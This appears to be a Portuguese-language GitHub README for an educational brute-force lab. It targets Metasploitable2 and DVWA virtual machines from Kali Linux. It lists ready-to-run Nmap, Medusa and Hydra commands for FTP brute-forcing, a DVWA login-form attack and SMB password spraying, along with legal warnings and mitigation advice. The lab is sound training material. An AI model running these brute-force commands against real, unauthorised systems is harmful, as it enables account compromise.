# Brute-Force Lab — Kali + Medusa (Desafio DIO)

## Resumo
Laboratório didático para demonstrar ataques de força-bruta em ambiente controlado usando Kali Linux e Medusa contra VMs vulneráveis (Metasploitable2 / DVWA). Este repositório contém documentação, wordlists e evidências (capturas) dos testes.

## Atenção legal e ética
Todos os testes foram executados exclusivamente em ambientes controlados e de propriedade do autor (VMs em VirtualBox). A execução dos comandos aqui descritos em sistemas de terceiros é ilegal e antiética.

## Ambiente (exemplo usado neste laboratório)
- Plataforma: VirtualBox (Host-Only / Internal Network)
- VMs utilizadas:
  - Kali Linux — IP: `192.168.56.100`
  - Metasploitable2 — IP: `192.168.56.101`
  - DVWA (opcional) — IP: `192.168.56.102`

> **Atenção:** substitua os IPs acima pelos IPs reais das suas VMs antes de executar comandos.

## Ferramentas
- Kali Linux
- Medusa
- Nmap
- (Opcional) Hydra, Burp Suite, enum4linux, smbclient

## Estrutura do repositório
- `README.md` — este arquivo
- `wordlists/` — wordlists usadas
- `scripts/` — comandos/shell scripts utilizados
- `images/` — capturas de tela das execuções (opcional)
- `results/` — (opcional) logs locais — adicione ao `.gitignore`

## Procedimentos (exemplos)
1. **Enumeração com Nmap**

```
nmap -sV -p- 192.168.56.101 -oN nmap_full_scan.txt
```

2. **Força-bruta FTP (Medusa)**

```
medusa -h 192.168.56.101 -u <FTP_USER> -P wordlists/ftp_passlist.txt -M ftp -f
```

3. **Form login (DVWA) — exemplo com Hydra**

```
hydra -l admin -P wordlists/web_passlist.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^:F=incorrect"
```

4. **Password spraying SMB (Medusa)**

```
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/smb_passlist.txt -M smb
```

> Observe que o formato do formulário web varia por aplicação. Testes em formulários podem exigir adaptação do payload ou o uso de scripts personalizados.

## Como documentar cada teste
Para cada cenário (FTP, Web, SMB) registre:
- Objetivo do teste
- Data e hora
- IP alvo e versão do serviço
- Wordlists e usuários testados
- Comandos exatos
- Saídas relevantes (trechos e capturas)
- Resultado (acesso obtido? contas comprometidas?)
- Recomendações de mitigação

## Recomendações de mitigação (resumo)
- Política de senhas fortes e uso de MFA
- Rate limiting / lockout por tentativas falhas
- Monitoramento de logs e alertas
- Desativar serviços desnecessários / aplicar patches
- Hardening SMB (desativar SMBv1, segmentação de rede)

## Boas práticas ao publicar no GitHub
- **NUNCA** adicione senhas reais em repositório público.
- Use `/images/` para prints e anotações das execuções.
- Inclua um `LICENSE` (ex.: MIT) se desejar.
- Adicione `results/` ao `.gitignore` para não subir logs locais.

## Exemplo de comando para tornar scripts executáveis
```
chmod +x scripts/run_tests.sh
```

## Referências
- Kali Linux official docs
- Medusa documentation
- DVWA project
- Nmap manual
